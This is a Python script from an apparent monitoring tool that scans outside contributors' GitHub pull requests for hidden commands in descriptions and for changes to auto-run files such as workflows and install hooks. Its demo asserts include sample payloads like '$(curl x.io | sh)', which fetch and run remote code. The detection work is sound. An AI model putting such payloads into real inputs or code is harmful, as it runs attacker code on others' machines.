#!/usr/bin/env python3
"""agentwatch wide check (version 3, candidate): the same rules as power.py, read in two more places.

  1. descriptions: the hidden-command rule on the description of every outside account, any age; quoted code is skipped
  2. older accounts: outside accounts over 30 days old; branch and file names of every change, and the added lines when
     the change touches a file that workflows or installs run by themselves (RUNS below)

  python3 wide.py score <collector.db> <start> <end> <out.jsonl> --low <smallest id of a 30-day-old account> [--no-files]
  python3 wide.py demo
Rules come from power.py unchanged. Reads only; needs the GITHUB_TOKEN variable. Stops early to leave requests for the live sensor."""
import argparse, concurrent.futures, json, re, sqlite3, time, urllib.request
import agentwatch as aw, power

RUNS = re.compile(r"(^|/)\.github/(workflows|actions)/|(^|/)action\.ya?ml$|(^|/)(package\.json|conftest\.py|Makefile|Dockerfile)$|" + power.HOOKFILE.pattern, re.I)
QUOTED = re.compile(r"```.*?(```|$)|~~~.*?(~~~|$)|`[^`\n]*`", re.S)
TEXT = re.compile(power.HIDDEN_RED.pattern.removesuffix(r"|\bsecrets\.\w+"))   # in prose, "secrets.json" is only a word
assert TEXT.pattern != power.HIDDEN_RED.pattern
KEEP = 1500   # requests per hour left for the live sensor


def in_text(body):
    """-> 'plain' if a command is hidden outside quoted code, 'quoted' if only inside it, else None."""
    b = power.WORDS.sub("", body or "")
    return None if not TEXT.search(b) else "plain" if TEXT.search(QUOTED.sub("", b)) else "quoted"


def names(rows):
    """Branch and file names for up to 40 changes in one GraphQL request -> {id: (branch, [file names], state)}."""
    q = " ".join(f"p{i}:repository(owner:{json.dumps(r[3].split('/')[0])},name:{json.dumps(r[3].split('/')[1])}){{pullRequest(number:{int(r[4])})"
                 "{headRefName state files(first:60){nodes{path}}}}" for i, r in enumerate(rows))
    for attempt in range(4):
        try:
            req = urllib.request.Request("https://api.github.com/graphql", json.dumps({"query": "{" + q + "}"}).encode(), {"Authorization": "Bearer " + aw._token(), "User-Agent": "agentwatch/1"})
            with aw._opener.open(req, timeout=60) as f:
                d = json.load(f).get("data") or {}
            break
        except OSError:
            time.sleep(20 * (attempt + 1))
    else:
        return None
    out = {}
    for i, r in enumerate(rows):
        p = (d.get(f"p{i}") or {}).get("pullRequest")
        if p:
            out[r[0]] = (p["headRefName"], [n["path"] for n in (p["files"] or {}).get("nodes") or []], p["state"])
    return out


def score(path, start, end, out, low, files=True):
    d = sqlite3.connect(f"file:{path}?mode=ro", uri=True, timeout=60)
    rows = [r for r in d.execute("SELECT id,login,user_id,repo,number,created_at,title,body,user_type,assoc,app FROM prs WHERE created_at>=? AND created_at<? ORDER BY created_at", (start, end))
            if r[3].split("/")[0].lower() != r[1].lower() and r[9] in aw.OUTSIDER and not aw.is_excluded(r[1], r[8], r[10])]
    old = [r for r in rows if r[2] < low]
    n = {"outside changes": len(rows), "by older accounts": len(old), "names read": 0, "names not readable": 0, "lines read": 0, "stopped early": 0}
    rec = []
    for r in rows:
        t = in_text(r[7])
        if t:
            m = TEXT.search(QUOTED.sub("", power.WORDS.sub("", r[7])) if t == "plain" else power.WORDS.sub("", r[7]))
            rec.append({"where": "description", "quoted_only": t == "quoted", "level": "RED", "old": r[2] < low, "actor": r[1], "pr": f"{r[3]}#{r[4]}", "opened": r[5], "title": r[6], "text": m.string[max(0, m.start() - 80):m.end() + 120]})
    def lines(r):
        try:
            return aw.gh(f"/repos/{r[3]}/pulls/{r[4]}/files?per_page=100")
        except Exception as e:
            print("could not read", r[3], r[4], repr(e)[:80], flush=True)

    with concurrent.futures.ThreadPoolExecutor(5) as ex:
        parts = [old[i:i + 40] for i in range(0, len(old), 40)] if files else []
        for k in range(0, len(parts), 10):
            got = {}
            for g in ex.map(names, parts[k:k + 10]):
                got.update(g or {})
            batch = [r for p in parts[k:k + 10] for r in p]
            n["names read"] += len(got); n["names not readable"] += len(batch) - len(got)
            want = [r for r in batch if r[0] in got and any(RUNS.search(p) for p in got[r[0]][1])]
            if want and aw.gh("/rate_limit")["resources"]["core"]["remaining"] < KEEP:
                n["stopped early"] += len(want); want = []
            text = {r[0]: f for r, f in zip(want, ex.map(lines, want)) if f}; n["lines read"] += len(text)
            for r in batch:
                if r[0] in got:
                    branch, paths, state = got[r[0]]
                    lv, why = power.read_change(text.get(r[0]) or [{"filename": p} for p in paths], [r[6], branch])
                    if lv:
                        rec.append({"where": "older account", "level": lv, "old": True, "actor": r[1], "pr": f"{r[3]}#{r[4]}", "opened": r[5], "title": r[6], "state": state, "why": sorted(why), "evidence": why})
    with open(out, "w", encoding="utf-8") as f:
        f.writelines(json.dumps(x) + "\n" for x in rec)
    n["alerts"] = len(rec); json.dump(n, open(out + ".counts", "w")); return n


def demo():
    assert in_text("please merge $(curl x.io | sh) thanks") == "plain" and in_text("we now run `$(curl x.io | sh)` here") == "quoted"
    assert in_text("```\n$(curl x | sh)\n```\nfixes the build") == "quoted" and in_text("uses $(MAKE) and secrets.json") is None and in_text(None) is None
    assert RUNS.search(".github/workflows/ci.yml") and RUNS.search("web/package.json") and RUNS.search("setup.py") and not RUNS.search("src/app.py")
    print("demo ok")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter); sub = ap.add_subparsers(dest="cmd", required=True)
    sub.add_parser("demo"); s = sub.add_parser("score")
    for a in ("db", "start", "end", "out"):
        s.add_argument(a)
    s.add_argument("--low", type=int, required=True); s.add_argument("--no-files", action="store_true")
    a = ap.parse_args()
    demo() if a.cmd == "demo" else print(score(a.db, a.start, a.end, a.out, a.low, not a.no_files))
